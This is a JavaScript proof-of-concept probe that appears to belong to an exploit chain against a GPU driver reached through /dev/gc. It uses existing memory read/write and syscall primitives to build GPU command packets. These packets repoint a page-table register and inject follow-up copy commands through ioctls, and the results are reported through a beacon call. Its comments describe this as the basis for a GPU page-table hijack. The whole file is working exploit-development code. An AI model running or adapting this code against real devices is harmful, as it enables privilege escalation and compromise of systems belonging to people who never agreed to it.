// probe304 — can a SET and a following packet execute in one queued stream?
// probe300 showed that after SET 0x28ed=0x64de0005 and a READ (which flushes),
// a later COPY no longer executes. Here the SET block and the COPY block are
// injected back to back (only a close between, no read), and a single READ at
// the end flushes both.
//   pt=0x64de0005 -> the copies coalesce; a PT repoint + follow-up GPU command
//                    can be issued in one stream (the basis for the hijack).
//   pt=0xff00000  -> the SET takes effect before the next block is fetched; the
//                    repoint is a one-way door and cannot be followed by work.
globalThis.POC_ROUNDS = 2;
globalThis.POC_QUIET = false;
const READ = 0x40108129, FRAME = 0xc0488131, CLOSE = 0xc0088133;
let P = 0, F = 0, C = 0, ro = 0, fd = -1;
let setr = -2, closer = -2, copyr = -2, readr = -2, pt = 0, e = -9;
function zero(F) { for (let i = 0; i < 72; i++) write8(F + i, 0); }
function ibtail(F) {
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000); write32(F + 0x38, 0xc0011000);
}
function setframe(src) {
  zero(F);
  ibtail(F);
  write32(F + 0x04, 0x80000000);
  write32(F + 0x08, 0xc0044000);
  write32(F + 0x0c, 0x00000000);
  write32(F + 0x10, src);
  write32(F + 0x14, 0x00000000);
  write32(F + 0x18, 0x0000226e);
  write32(F + 0x1c, 0x00000000);
}
function setset(reg, value) {
  zero(F);
  ibtail(F);
  write32(F + 0x04, 0xc0016800);
  write32(F + 0x08, reg - 0x2000);
  write32(F + 0x0c, value);
  write32(F + 0x10, 0xc0031000);
}
function poc_prepare() {
  const s = '/dev/gc'; P = malloc(8);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i)); write8(P + s.length, 0);
  F = malloc(72); C = malloc(8); ro = malloc(16);
  for (let i = 0; i < 8; i++) write8(C + i, 0);
  globalThis.PROBE_OUTPUTS = [{ tag: 'r', addr: ro, length: 16 }];
}
function u64(a) { const b = native_context.stage.backing; return BigInt(stage_view.getUint32(a - b, true)) | (BigInt(stage_view.getUint32(a - b + 4, true)) << 32n); }
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  // set frame, close, copy frame, read — the copy is injected before anything
  // flushes the SET block.
  setset(0x28ed, 0x64de0005);
  return [
    { rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: 'set' },
    { rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: 'close' },
    { rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: 'copy' },
    { rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: 'read' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  if (R === 0) { fd = v[1] === null ? -1 : Number(BigInt.asIntN(64, v[1])); return false; }
  setr = v[1] === null ? -2 : Number(BigInt.asIntN(64, v[1]));
  closer = v[2] === null ? -2 : Number(BigInt.asIntN(64, v[2]));
  copyr = v[3] === null ? -2 : Number(BigInt.asIntN(64, v[3]));
  readr = v[4] === null ? -2 : Number(BigInt.asIntN(64, v[4]));
  pt = Number((u64(ro) >> 8n) & 0xffffffffn);
  try { e = read_uint32(read_memory(Number(BigInt.asIntN(64, v[v.length - 1])), 4, 'e'), 0); } catch (x) { e = -3; }
  return true;
}
function poc_finish() {
  const h = (x) => '0x' + (x >>> 0).toString(16);
  beacon('P304', `fd=${fd}|set=${setr}|close=${closer}|copy=${copyr}|read=${readr}|pt=${h(pt)}|e${e}`);
}
